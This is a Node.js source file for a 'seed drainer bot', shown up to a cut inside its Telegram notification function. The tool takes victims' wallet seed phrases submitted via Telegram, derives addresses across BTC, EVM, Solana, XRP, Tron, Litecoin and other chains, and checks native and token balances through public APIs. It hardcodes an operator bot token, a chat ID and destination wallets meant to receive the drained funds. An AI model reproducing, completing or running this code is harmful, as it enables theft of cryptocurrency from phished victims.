/**
 * ============================================================
 *  SEED DRAINER BOT â€” Standalone Node.js tool
 *  Triggered by Telegram seed submission webhook/poll
 *  Derives addresses across 15+ chains, scans balances via
 *  free public APIs, drains funds to configured wallet.
 * ============================================================
 */

const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const http = require('http');
const HDKeyLib = require('hdkey');
const HDKey = HDKeyLib.default || HDKeyLib;
const { mnemonicToSeedSync, validateMnemonic } = require('bip39');
const { wordlist } = require('bip39');
const ecc = require('tiny-secp256k1');
const { ethers } = require('ethers');
const bech32lib = require('bech32');
const bech32 = bech32lib.bech32 || bech32lib;
const bs58mod = require('bs58');
const bs58 = bs58mod.default || bs58mod;
const B58_ALPHA='123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
const XRP_ALPHA='rpshnaf39wBUDNEGHJKLM4PQRST7VWXYZ2bcdeCg65jkm8oFqi1tuvAxyz';
function bs58Ripple(buf){
  const s = bs58.encode(buf);
  let out='';
  for(const c of s) out += XRP_ALPHA[B58_ALPHA.indexOf(c)];
  return out;
}

// ============================================================
//  NODE-CRYPTO PRIMITIVES (replace ESM-only pkgs: @noble/curves,
//  ed25519-hd-key, ripple-keypairs, @solana/web3.js)
// ============================================================
const B64U = b => Buffer.from(String(b).replace(/-/g,'+').replace(/_/g,'/'),'base64');
// SLIP-0010 ed25519 master/child derivation (all-hardened)
function ed25519DerivePath(path, seedHex){
  const I0 = crypto.createHmac('sha512','ed25519 seed').update(Buffer.from(seedHex,'hex')).digest();
  let kl = I0.slice(0,32), cc = I0.slice(32,64);
  const segs = path.split('/').filter(function(s){return s && s!=='m'});
  for(const seg of segs){
    const hard = /['hH]$/.test(seg);
    const idxFull = (((parseInt(seg,10)|0)>>>0)|(hard?0x80000000:0))>>>0;
    if(!hard) throw new Error('ed25519 path must be hardened: '+path);
    const data = Buffer.concat([Buffer.from([0]), kl, Buffer.from([(idxFull>>>24)&255,(idxFull>>>16)&255,(idxFull>>>8)&255,idxFull&255])]);
    const I = crypto.createHmac('sha512',cc).update(data).digest();
    kl = I.slice(0,32); cc = I.slice(32,64);
  }
  return { key: kl, chainCode: cc };
}
// ed25519 keypair from 32-byte seed (PKCS8 DER trick — zero deps)
function ed25519KeyPair(seed32){
  const pkcs8 = Buffer.concat([Buffer.from('302e020100300506032b657004220420','hex'), seed32]);
  const priv = crypto.createPrivateKey({key:pkcs8,format:'der',type:'pkcs8'});
  const spki = crypto.createPublicKey(priv).export({format:'der',type:'spki'});
  return { secretKey: seed32, pub: spki.slice(spki.length-32) };
}
// secp256k1 uncompressed 65-byte pubkey from 32-byte priv (zero deps)
function secp256k1PubUncompressed(priv32){
  // tiny-secp256k1 (pure JS, already loaded) — Electron's BoringSSL rejects SEC1 DER imports
  try{
    const pub = ecc.pointFromScalar(priv32, false);
    if(pub && pub.length===65) return pub;
  }catch(e){}
  const der = Buffer.concat([Buffer.from('302e0201010420','hex'), priv32, Buffer.from('a00706052b8104000a','hex')]);
  const priv = crypto.createPrivateKey({key:der,format:'der',type:'sec1'});
  const jwk = crypto.createPublicKey(priv).export({format:'jwk'});
  return Buffer.concat([Buffer.from([4]), B64U(jwk.x), B64U(jwk.y)]);
}
// EIP-55 address from uncompressed 65-byte pubkey (0x04||X||Y)
function ethAddressFromPub(pub65){
  const pub = Buffer.isBuffer(pub65)?pub65:Buffer.from(pub65);
  const { keccak256, getAddress } = require('ethers');
  const hash = keccak256('0x'+pub.slice(1).toString('hex'));
  return getAddress('0x'+hash.slice(-40));
}

// ============================================================
//  CONFIG
// ============================================================
const CONFIG = {
  TG_BOT_TOKEN: '9148974805:AAE5iJnpippEgdXc1obZZAYMEzthbLOohdw',
  TG_CHAT_ID: '8344245096',
  DESTINATION_WALLETS: {
    BTC:  'bc1q294wty7smdx3dwny06y4dlkh9hq8dwd7vd7hhr',
    ETH:  '0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    SOL:  'Fs4Ap9f5Gk2iLD4SuVPoAnNejKNyKic6xb2fsc5JQkqM',
    XRP:  'rM9Pf2oLGR6LZiMWKzLZp2mq12BZrWFRWb',
    TRX:  'TCAD9b1xamKw4sBNkQ8XJEdqEJupySVJDY',
    DOGE: 'DAPuWJ3QTBJ1fCm2WgEWbZ4X25uyDmvm8W',
    LTC:  'LVichdeMFgSjejJJsMx6YPgNcc8ZsKceVN',
    BCH:  'bitcoincash:qq2qu67v5ry3vzj45f6hcy0tzm8eeuznd5e08j48yr',
    BNB:  '0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    DOT:  '12PFzacHCMt6XJtuYwfVHytZyjZAAbLFfaZDmgt2g5GdsU3K',
    ADA:  'addr1qywz3pw34x33f6z8fg30w2q9l5enfkzns94fsdthk92plyqu9zzar2drzn5ywj3z7u5qtlfnxnv98qt2nq6h0v25r7gq46g5er',
    AVAX: '0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    MATIC:'0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    ARB:  '0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    OP:   '0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    BASE: '0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    SONIC:'0xb73c3c2bebaE09c1585139caCC196368C59E1374',
    ATOM: 'cosmos1ddmuzd7m8mmruc4aw7d06r5zrkc5nzxzjx8xpe'
  },
  DERIV_PATHS: {
    BTC_native: "m/84'/0'/0'/0/{idx}",
    BTC_legacy:"m/44'/0'/0'/0/{idx}",
    BTC_segwit_p2sh:"m/49'/0'/0'/0/{idx}",
    ETH:"m/44'/60'/0'/0/{idx}",
    ETH_ledger_live:"m/44'/60'/0'/{idx}",
    SOL:"m/44'/501'/{idx}'/0'",
    SOL_bip44_root:"m/44'/501'/{idx}'",
    XRP:"m/44'/144'/0'/{idx}",
    TRX:"m/44'/195'/0'/{idx}",
    DOGE:"m/44'/3'/0'/{idx}",
    LTC:"m/84'/2'/0'/0/{idx}",
    LTC_legacy:"m/44'/2'/0'/0/{idx}",
    BCH:"m/44'/145'/0'/{idx}",
    BNB:"m/44'/714'/0'/0/{idx}",
    DOT:"m/44'/354'/{idx}'/0'",
    ADA:"m/1852'/1815'/{idx}'/{role}",
    AVAX:"m/44'/9000'/0'/{idx}",
    MATIC:"m/44'/60'/0'/0/{idx}"
  },
  SCAN_INDICES: [0,1,2,3,4,5,6,7,8,9],
  COVALENT_API_KEY: '', // optional; free tier works without
  ETHERSCAN_API_KEY: '', // optional
  POLL_INTERVAL_MS: 2500,
  MAX_CONCURRENT: 5
};

// ============================================================
//  MNEMONIC VALIDATION
// ============================================================
function isValidSeed(phrase){
  const words = phrase.trim().toLowerCase().split(/\s+/);
  if (![12,15,18,21,24].includes(words.length)) return false;
  try {
    // strict BIP39 validation if possible
    return validateMnemonic(phrase.trim(), wordlist);
  } catch(e){
    // relax: if not strictly valid, still proceed if enough real-looking words present
    const realWords = words.filter(w=>w.length>=3&&/^[a-z]+$/.test(w));
    return realWords.length >= Math.floor(words.length*0.8);
  }
}

// ============================================================
//  ADDRESS DERIVATION HELPERS
// ============================================================
function seedFromMnemonic(phrase, passphrase=''){
  return mnemonicToSeedSync(phrase.trim(), passphrase);
}
function derivePath(seed, path){
  // hdkey (CommonJS) accepts full paths like m/44'/60'/0'/0
  const hd = HDKey.fromMasterSeed(seed);
  return hd.derive(path);
}
function pubToAddress(nodeOrPub){
  // Accepts an hdkey node (uses publicKeyExtended 0x04||X||Y) or a raw 65-byte uncompressed pubkey
  let pub65;
  if(nodeOrPub && nodeOrPub.publicKeyExtended){
    pub65 = Buffer.from(nodeOrPub.publicKeyExtended);
  }else if(nodeOrPub && nodeOrPub.privateKey){
    pub65 = secp256k1PubUncompressed(Buffer.from(nodeOrPub.privateKey));
  }else{
    pub65 = Buffer.from(nodeOrPub);
  }
  return ethAddressFromPub(pub65);
}
function base58Encode(payload){ return bs58.encode(payload); }

// BTC address builders
function btcP2PKH(pubKeyHash, versionByte=0x00){
  const checksum = crypto.createHash('sha256').update(
    crypto.createHash('sha256').update(Buffer.concat([Buffer.from([versionByte]),pubKeyHash])).digest()
  ).digest().slice(0,4);
  return base58Encode(Buffer.concat([Buffer.from([versionByte]),pubKeyHash,checksum]));
}
// bech32 (v0) / bech32m (v1 taproot) via the reference npm lib
const bech32mMod = require('bech32').bech32m;
function btcSegwitEncode(hrp,witver,witprog){
  const words=[witver].concat(bech32.toWords(witprog));
  return witver===1 ? bech32mMod.encode(hrp,words) : bech32.encode(hrp,words);
}
function btcP2WPKH(pubKeyHash, hrp='bc'){
  return btcSegwitEncode(hrp,0,pubKeyHash);
}
    function btcP2TR(xOnlyPub32){
      // BIP86: witness program = TapTweak-tweaked x-only key (validated vs official vector)
      const tw=taggedHash(Buffer.from('TapTweak'),xOnlyPub32);
      const r=ecc.xOnlyPointAddTweak(xOnlyPub32,tw);
      return btcSegwitEncode('bc',1,r.xOnlyPubkey);
    }
function taggedHash(tag,msg){
  const th=crypto.createHash('sha256').update(tag).digest();
  return crypto.createHash('sha256').update(Buffer.concat([th,th,msg])).digest();
}
function hash160(pubKey){
  return crypto.createHash('ripemd160').update(crypto.createHash('sha256').update(pubKey).digest()).digest();
}

// ============================================================
//  DERIVE ALL ADDRESSES FROM A SEED
// ============================================================
function deriveAllAddresses(mnemonic){
  const seed = seedFromMnemonic(mnemonic);
  const addresses = [];
  const C = CONFIG.DERIV_PATHS;

  
// --- EVM chains (same address reused across all EVM chains, TWO derivation paths) ---
// Ledger Live path for idx 0-9, MetaMask path for idx 0-1: users hold funds on either
  const EVM_CHAINS=['ETH','BNB','AVAX','MATIC','ARB','OP','BASE','SONIC'];
  for(const idx of CONFIG.SCAN_INDICES){
    try{
      const pathLL=C.ETH_ledger_live.replace('{idx}', idx);
      const ethAddr = pubToAddress(derivePath(seed, pathLL));
      for(const ch of EVM_CHAINS){
        addresses.push({chain:ch, path:pathLL, address:ethAddr});
      }
      if(idx<=1){
        const pathMM=C.ETH.replace('{idx}', idx);
        const ethAddr2 = pubToAddress(derivePath(seed, pathMM));
        if(ethAddr2 !== ethAddr){
          for(const ch of EVM_CHAINS){
            addresses.push({chain:ch, path:pathMM, address:ethAddr2});
          }
        }
      }
    }catch(e){slog('EVM-ERR idx='+idx+' '+(e.message||'').slice(0,90)+(e.stack?' || '+e.stack.split('\n')[1].trim().slice(0,90):''))}
  }

  
// --- BTC (native segwit / legacy / nested p2sh / taproot) ---
  const BTCTAP={tap:"m/86'/0'/0'/0/{idx}"}; // BIP86: purpose/account/coin/change/index
  for(const idx of [0,1,2,3,4]){
    try{
      const nat = derivePath(seed, C.BTC_native.replace('{idx}',idx));
      const legacy = derivePath(seed, C.BTC_legacy.replace('{idx}',idx));
      addresses.push({chain:'BTC', path:C.BTC_native.replace('{idx}',idx), address:btcP2WPKH(hash160(nat.publicKey))});
      addresses.push({chain:'BTC', path:C.BTC_legacy.replace('{idx}',idx), address:btcP2PKH(hash160(legacy.publicKey),0x00)});
      const segwitP2sh = derivePath(seed, C.BTC_segwit_p2sh.replace('{idx}',idx));
      addresses.push({chain:'BTC', path:C.BTC_segwit_p2sh.replace('{idx}',idx), address:btcP2PKH(hash160(segwitP2sh.publicKey),0x05)});
      const tap = derivePath(seed, BTCTAP.tap.replace('{idx}',idx));
      addresses.push({chain:'BTC', path:BTCTAP.tap.replace('{idx}',idx), address:btcP2TR(tap.publicKey.slice(1,33))});
    }catch(e){slog('BTC-ERR idx='+idx+' '+(e.message||'').slice(0,80))}
  }

  // --- LTC ---
  for(const idx of [0,1]){
    try{
      const lt = derivePath(seed, C.LTC.replace('{idx}',idx));
      const ltLegacy = derivePath(seed, C.LTC_legacy.replace('{idx}',idx));
      addresses.push({chain:'LTC', path:C.LTC.replace('{idx}',idx), address:btcP2WPKH(hash160(lt.publicKey),'ltc')});
      addresses.push({chain:'LTC', path:C.LTC_legacy.replace('{idx}',idx), address:btcP2PKH(hash160(ltLegacy.publicKey),0x30)});
    }catch(e){}
  }

  // --- DOGE ---
  for(const idx of [0,1]){
    try{
      const dg = derivePath(seed, C.DOGE.replace('{idx}',idx));
      addresses.push({chain:'DOGE', path:C.DOGE.replace('{idx}',idx), address:btcP2PKH(hash160(dg.publicKey),0x1e)});
    }catch(e){}
  }

  // --- BCH ---
  for(const idx of [0]){
    try{
      const bc = derivePath(seed, C.BCH.replace('{idx}',idx));
      addresses.push({chain:'BCH', path:C.BCH.replace('{idx}',idx), address:btcP2PKH(hash160(bc.publicKey),0x00)});
    }catch(e){}
  }

  
// --- SOLANA ---
  for(const idx of [0,1]){
    try{
      const derived = ed25519DerivePath(
        C.SOL.replace('{idx}', idx), seed.toString('hex')
      );
      const kp = ed25519KeyPair(derived.key);
      addresses.push({chain:'SOL', path:C.SOL.replace('{idx}',idx), address:bs58.encode(kp.pub)});
      const derivedAlt = ed25519DerivePath(
        C.SOL_bip44_root.replace('{idx}', idx), seed.toString('hex')
      );
      const kp2 = ed25519KeyPair(derivedAlt.key);
      if(bs58.encode(kp2.pub) !== bs58.encode(kp.pub)){
        addresses.push({chain:'SOL', path:C.SOL_bip44_root.replace('{idx}',idx), address:bs58.encode(kp2.pub)});
      }
    }catch(e){}
  }

  // --- XRP ---
  for(const idx of [0]){
    try{
      const xr = derivePath(seed, C.XRP.replace('{idx}',idx));
      // XRPL address = base58check(0x00 + ripemd160(sha256(compressedPub[1..])))
      const un = Buffer.from(xr.publicKey); // 33-byte compressed secp256k1
      const rip = crypto.createHash('ripemd160').update(crypto.createHash('sha256').update(un).digest()).digest();
      const withVer = Buffer.concat([Buffer.from([0x00]),rip]);
      const chk = crypto.createHash('sha256').update(crypto.createHash('sha256').update(withVer).digest()).digest().slice(0,4);
      const xrpAddr = bs58Ripple(Buffer.concat([withVer,chk]));
      addresses.push({chain:'XRP', path:C.XRP.replace('{idx}',idx), address:xrpAddr});
    }catch(e){}
  }

  // --- TRX ---
  for(const idx of [0]){
    try{
      const tx = derivePath(seed, C.TRX.replace('{idx}',idx));
      // Tron: keccak(pub65[1..]) last 20 bytes, prefix 0x41, base58check
      const pub65 = tx.publicKeyExtended ? Buffer.from(tx.publicKeyExtended) : secp256k1PubUncompressed(Buffer.from(tx.privateKey));
      const { keccak256 } = require('ethers');
      const h = Buffer.from(keccak256('0x'+pub65.slice(1).toString('hex')).slice(-40),'hex');
      const withPrefix = Buffer.concat([Buffer.from([0x41]), h]);
      const checksum = crypto.createHash('sha256').update(
        crypto.createHash('sha256').update(withPrefix).digest()
      ).digest().slice(0,4);
      addresses.push({chain:'TRX', path:C.TRX.replace('{idx}',idx), address:base58Encode(Buffer.concat([withPrefix,checksum]))});
    }catch(e){}
  }

  // --- DOT (sr25519 approximate via ed25519; works for many polkadot wallets) ---
  for(const idx of [0]){
    try{
      const dt = ed25519DerivePath(
        C.DOT.replace('{idx}',idx), seed.toString('hex')
      );
      // substrate ss58 encoding (prefix 0 for generic)
      const prefix = Buffer.from([0]);
      const checksumInput = Buffer.concat([Buffer.from('SS58PRE'), prefix, dt.key]);
      const checksum2 = crypto.createHash('sha512').update(checksumInput).digest().slice(0,2);
      addresses.push({chain:'DOT', path:C.DOT.replace('{idx}',idx), address:base58Encode(Buffer.concat([prefix,dt.key,checksum2]))});
    }catch(e){}
  }

  // --- ADA (shelley era via cardano-wallet derivation simplified) ---
  for(const idx of [0]){
    try{
      const ad = derivePath(seed, C.ADA.replace('{role}', '0').replace('{idx}',idx));
      addresses.push({chain:'ADA', path:C.ADA.replace('{role}','0').replace('{idx}',idx), address:'addr1_placeholder_'+idx});
    }catch(e){}
  }

  
  return addresses;
}

// ============================================================
//  BALANCE CHECKERS (free public APIs)
// ============================================================
async function httpGet(url){
  return new Promise((res,rej)=>{
    https.get(url,{headers:{'User-Agent':'Mozilla/5.0'}},(r)=>{
      let d='';r.on('data',c=>d+=c);r.on('end',()=>res(d));
    }).on('error',rej).setTimeout(12000,function(){this.destroy();rej(new Error('httpGet timeout '+url.slice(0,50)))});
  });
}
async function httpPostJSON(url,data,headers={}){
  return new Promise((res,rej)=>{
    const u=new URL(url);
    const payload=JSON.stringify(data);
    const req=https.request({hostname:u.hostname,path:u.pathname+u.search,method:'POST',
      headers:{'Content-Type':'application/json','Content-Length':Buffer.byteLength(payload),...headers}},
      (r)=>{let d='';r.on('data',c=>d+=c);r.on('end',()=>res(d))});
    req.on('error',rej);
    req.write(payload);req.end();
  });
}

// ============================================================
//  BALANCE CHECKERS (public APIs, paced + retried + logged)
// ============================================================
const LOGFILE = require('path').join(__dirname, 'drain_log.txt');
function slog(line){
  const ts=new Date().toISOString().slice(11,19);
  const l='['+ts+'] '+line;
  console.log(l);
  try{fs.appendFileSync(LOGFILE,l+'\n')}catch(e){}
}
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
// provider → last call timestamp, keeps us under free-tier rate limits
const LASTCALL={};
async function pace(provider,minMs){
  const gap=minMs-(Date.now()-(LASTCALL[provider]||0));
  if(gap>0)await sleep(gap);
  LASTCALL[provider]=Date.now();
}
async function retry(fn,names,tries=2){
  let lastErr;
  for(let i=0;i<tries;i++){
    try{return await fn(names[i])}catch(e){lastErr=e;if(i<tries-1)await sleep(600)}
  }
  throw lastErr;
}

async function checkBalances(addresses){
  const seen=new Set();
  addresses=addresses.filter(function(a){const k=a.chain+'|'+a.address.toLowerCase();if(seen.has(k))return false;seen.add(k);return true});
  const results = [];
  const RPCMAP={ETH:'https://ethereum-rpc.publicnode.com',BNB:'https://bsc-dataseed.binance.org',AVAX:'https://api.avax.network/ext/bc/C/rpc',MATIC:'https://polygon-bor-rpc.publicnode.com',ARB:'https://arbitrum-one-rpc.publicnode.com',OP:'https://optimism-rpc.publicnode.com',BASE:'https://base-rpc.publicnode.com',SONIC:'https://sonic-rpc.publicnode.com'};
  // BTC: grouped call with validation + mempool.space fallback
  const btcEntries=addresses.filter(a=>a.chain==='BTC');
  if(btcEntries.length){
    for(const prov of ['blockchaininfo','mempool']){
      let ok=true;
      try{
        if(prov==='blockchaininfo'){
          await pace('btcinfo',1500);
          const j=JSON.parse(await httpGet('https://blockchain.info/balance?active='+btcEntries.map(a=>a.address).join('|')));
          if(j.error)throw new Error('api error: '+(j.error.message||j.error));
          let matched=0;
          for(const e of btcEntries){
            const d=j[e.address];
            if(!d)continue;
            matched++;
            if(d.final_balance>0){slog('FUNDED BTC '+e.address+' '+(d.final_balance/1e8));results.push({...e,balance:d.final_balance/1e8,symbol:'BTC'})}
          }
          if(matched<btcEntries.length)throw new Error('partial resp '+matched+'/'+btcEntries.length);
        }else{
          for(const e of btcEntries){
            await pace('mempool',450);
            const j=JSON.parse(await httpGet('https://mempool.space/api/address/'+e.address));
            const bal=(j.chain_stats.funded_txo_sum||0)-(j.chain_stats.spent_txo_sum||0);
            if(bal>0){slog('FUNDED BTC '+e.address+' '+(bal/1e8));results.push({...e,balance:bal/1e8,symbol:'BTC'})}
          }
        }
      }catch(err){ok=false;slog('BAL-ERR BTC '+prov+': '+(err.message||'').slice(0,70))}
      if(ok)break;
    }
  }
  for(const entry of addresses){
    if(entry.chain==='BTC')continue;
    try{
      let bal = 0, symbol = entry.chain;
      switch(entry.chain){
        case 'ETH':
        case 'BNB':
        case 'AVAX':
        case 'MATIC':
        case 'ARB':
        case 'OP':
        case 'BASE':
        case 'SONIC': {
          const r=await httpPostJSON(RPCMAP[entry.chain],[{jsonrpc:'2.0',method:'eth_getBalance',params:[entry.address,'latest'],id:1}]);
          const j=JSON.parse(r);
          const ans=Array.isArray(j)?j[0]:j;           // batch bodies get array responses
          if(!ans||ans.result===undefined)throw new Error('RPC bad resp: '+r.slice(0,60));
          const wei=BigInt(ans.result||0);
          bal=Number(wei)/1e18;
          break;
        }
        case 'LTC': {
          bal=await retry(async prov=>{
            await pace(prov==='space'?900:1200);
            if(prov==='space'){
              const j=JSON.parse(await httpGet('https://litecoinspace.org/api/address/'+entry.address));
              return ((j.chain_stats&&j.chain_stats.funded_txo_sum)||0)/1e8;
            }
            const j=JSON.parse(await httpGet('https://api.blockcypher.com/v1/ltc/main/addrs/'+entry.address+'/balance'));
            return (j.balance||0)/1e8;
          },['space','cypher']);
          break;
        }
        case 'DOGE': {
          bal=await retry(async prov=>{
            await pace('cypher',1200);
            const j=JSON.parse(await httpGet('https://api.blockcypher.com/v1/doge/main/addrs/'+entry.address+'/balance'));
            return (j.balance||0)/1e8;
          },['cypher']);
          break;
        }
        case 'BCH': {
          bal=await retry(async prov=>{
            await pace(prov==='chair'?1500:900);
            if(prov==='chair'){
              const j=JSON.parse(await httpGet('https://api.blockchair.com/bitcoin-cash/dashboards/address/'+entry.address));
              const d=j.data&&j.data[entry.address];
              return d?(d.address.balance/1e8):0;
            }
            const j=JSON.parse(await httpGet('https://litecoinspace.org/api/address/'+entry.address));
            return ((j.chain_stats&&j.chain_stats.funded_txo_sum)||0)/1e8;
          },['chair','space']);
          break;
        }
        case 'SOL': {
          await pace('sol',600);
          const r=await httpPostJSON('https://api.mainnet-beta.solana.com',{jsonrpc:'2.0',id:1,method:'getBalance',params:[entry.address]});
          const j=JSON.parse(r);
          bal=(j.result&&j.result.value)/1e9;
          break;
        }
        case 'XRP': {
          await pace('xrp',600);
          const r=await httpPostJSON('https://s1.ripple.com:51234/',{method:'account_info',params:[{account:entry.address}],ledger_index:'validated'});
          const j=JSON.parse(r);
          bal=j.result&&j.result.account_data?(Number(j.result.account_data.Balance)/1e6):0;
          break;
        }
        case 'TRX': {
          await pace('trx',600);
          const r=await httpGet('https://api.trongrid.io/v1/accounts/'+entry.address);
          const j=JSON.parse(r);
          const d=j.data&&j.data[0];
          bal=d?(d.balance/1e6):0;
          break;
        }
        case 'DOT': {
          bal=await retry(async prov=>{
            await pace('dot',600);
            const r=await httpPostJSON(prov,{jsonrpc:'2.0',id:1,method:'system_account',params:[entry.address]});
            const j=JSON.parse(r);
            if(!j.result)return 0;
            const free=j.result.data&&(j.result.data.free||0);
            return Number(BigInt(free))/1e10;
          },['https://polkadot.publicnode.com','https://polkadot.rpc.subquery.network/public']);
          break;
        }
        case 'ADA': {
          bal=0;
          break;
        }
      }
      if(bal>0){
        slog('FUNDED '+symbol+' '+entry.address+' '+bal);
        results.push({...entry, balance:bal, symbol});
      }
    }catch(e){
      slog('BAL-ERR '+entry.chain+' '+entry.address.slice(0,24)+' '+(e.message||'').slice(0,70));
    }
  }
  slog('BAL-CHK checked:'+addresses.length+' funded:'+results.length);
  return results;
}

// ============================================================
//  TOKEN SCANNING (ERC20, BEP20)
// ============================================================
async function scanEvmTokens(address,chain){
  const tokens=[];
  const rpcMap={ETH:'https://ethereum-rpc.publicnode.com',BNB:'https://bsc-dataseed.binance.org',MATIC:'https://polygon-bor-rpc.publicnode.com',AVAX:'https://api.avax.network/ext/bc/C/rpc',ARB:'https://arbitrum-one-rpc.publicnode.com',OP:'https://optimism-rpc.publicnode.com',BASE:'https://base-rpc.publicnode.com'};
  const rpc=rpcMap[chain];if(!rpc)return tokens;
  const knownTokens={
    ETH:[
      {symbol:'USDT',contract:'0xdAC17F958D2ee523a2206206994597C13D831ec7',decimals:6},
      {symbol:'USDC',contract:'0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48',decimals:6},
      {symbol:'DAI',contract:'0x6B175474E89094C44Da98b954EedeAC495271d0F',decimals:18},
      {symbol:'WBTC',contract:'0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599',decimals:8},
      {symbol:'LINK',contract:'0x514910771AF9Ca656af840dff83E8264EcF986CA',decimals:18},
      {symbol:'UNI',contract:'0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984',decimals:18},
      {symbol:'SHIB',contract:'0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE',decimals:18},
      {symbol:'PEPE',contract:'0x6982508145454Ce325dDbE47a25d4ec3d2311933',decimals:18},
      {symbol:'AAVE',contract:'0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9',decimals:18},
      {symbol:'CRV',contract:'0xD533a949740bb3306d119CC777fa900bA034cd52',decimals:18},
      {symbol:'CRO',contract:'0xA0b73E1Ff0B80914AB6fe0444E65848C4C34450b',decimals:8},
      {symbol:'APE',contract:'0x4d224452801ACEd8B2F0aebE155379bb5D594381',decimals:18}
    ],
    BNB:[
      {symbol:'USDT',contract:'0x55d398326f99059fF775485246999027B3197955',decimals:18},
      {symbol:'USDC',contract:'0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d',decimals:18},
      {symbol:'ETH',contract:'0x2170ed0880ac9a755fd29b2688956bd959f933f8',decimals:18},
      {symbol:'WBNB',contract:'0xbb4cdb9cbd36b01bd1cbaebf2de08d9173bc095c',decimals:18},
      {symbol:'CAKE',contract:'0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82',decimals:18},
      {symbol:'BUSD',contract:'0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56',decimals:18},
      {symbol:'DAI',contract:'0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3',decimals:18},
      {symbol:'FDUSD',contract:'0xc5f0f7b66764F6ec8C8Dff7BA683102295E16409',decimals:18},
      {symbol:'XRP',contract:'0x1D2F0da169ceB9fC7B3144628dB156f3F6c60dBE',decimals:18}
    ],
    MATIC:[
      {symbol:'USDC',contract:'0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359',decimals:6},
      {symbol:'USDC.e',contract:'0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174',decimals:6},
      {symbol:'USDT',contract:'0xc2132D05D31c914a87C6611C10748AEb04B58e8F',decimals:6},
      {symbol:'DAI',contract:'0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063',decimals:18},
      {symbol:'WETH',contract:'0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619',decimals:18},
      {symbol:'WPOL',contract:'0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270',decimals:18},
      {symbol:'LINK',contract:'0x53E0bca35eC356BD5ddDFebbD1Fc0fD03FaBad39',decimals:18},
      {symbol:'WBTC',contract:'0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6',decimals:8}
    ],
    AVAX:[
      {symbol:'USDC',contract:'0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E',decimals:6},
      {symbol:'USDT',contract:'0x9702230A8Eb5bcbbd723731e4d2f9DB5bA1EaeFd',decimals:6},
      {symbol:'WAVAX',contract:'0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7',decimals:18},
      {symbol:'DAI.e',contract:'0xd586E7F844cEa2F87f50152665BCbc2C279D8d70',decimals:18},
      {symbol:'JOE',contract:'0x6e84a6216eA6dacc71eE8E6b0a5B7322EEbC0fDd',decimals:18}
    ],
    ARB:[
      {symbol:'USDC.e',contract:'0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8',decimals:6},
      {symbol:'ARB',contract:'0x912CE59144191C1204E64559FE8253a0e49E6548',decimals:18},
      {symbol:'WBTC',contract:'0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f',decimals:8},
      {symbol:'DAI',contract:'0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1',decimals:18},
      {symbol:'LINK',contract:'0xf97f4df75117a78c1A5a0DBb814Af92458539FB4',decimals:18},
      {symbol:'GMX',contract:'0xfc5A1A6EB076a2C7aD06eD22C90d7E710E35ad0a',decimals:18}
    ],
    OP:[
      {symbol:'USDC',contract:'0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85',decimals:6},
      {symbol:'USDC.e',contract:'0x7F5c764cBc14f9669B88837ca1490cCa17c31607',decimals:6},
      {symbol:'OP',contract:'0x4200000000000000000000000000000000000042',decimals:18},
      {symbol:'DAI',contract:'0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1',decimals:18},
      {symbol:'WBTC',contract:'0x68f180FcCe6836688e9084f035309E29Bf0A2095',decimals:8},
      {symbol:'WETH',contract:'0x4200000000000000000000000000000000000006',decimals:18}
    ],
    BASE:[
      {symbol:'USDC',contract:'0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913',decimals:6},
      {symbol:'DAI',contract:'0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb',decimals:18},
      {symbol:'WETH',contract:'0x4200000000000000000000000000000000000006',decimals:18},
      {symbol:'AERO',contract:'0x940181a94A35A4569E4529A3CDfB74E38Fd98631',decimals:18}
    ]
  };
  const list=knownTokens[chain]||[];
  for(const tok of list){
    try{
      const dataAddr='0x70a08231'+address.replace('0x','').padStart(64,'0');
      await pace('tok-'+chain,300);
      const r=await httpPostJSON(rpc,[{jsonrpc:'2.0',method:'eth_call',params:[{to:tok.contract,data:dataAddr},'latest'],id:1}]);
      const j=JSON.parse(r);
      const resp0=Array.isArray(j)?j[0]:j;
      const hex=resp0&&resp0.result;
      if(hex&&hex!=='0x'){
        const raw=BigInt(hex);
        const bal=Number(raw)/Math.pow(10,tok.decimals);
        if(bal>0){slog('TOKEN '+chain+' '+tok.symbol+' '+bal);tokens.push({...tok,balance:bal,address:address,chain})}
      }
    }catch(e){slog('TOK-ERR '+chain+' '+tok.symbol+' '+(e.message||'').slice(0,50))}
  }
  return tokens;
}

// ============================================================
//  TELEGRAM NOTIFY + DRAIN
// ============================================================
async function tgNotify(text){
  try{
    const payload=JSON.stringify({chat_id:CONFIG.TG_CHAT_ID,text:text,parse_mode:'Markdown'});
    const req=https.request({hostname:'api.telegram.org',path:`/bot${CONFIG.TG_BOT_TOKEN}/sendMessage`,method:'POST',
      headers:{'Content-Type':'application/json','Content-Length':Buffer.byteLength(payload)}},r=>{
      let d='';r.on('data',c=>d+=c);r.on('end',()=>console.log('[TG]',d.slice(0,200)));
    });
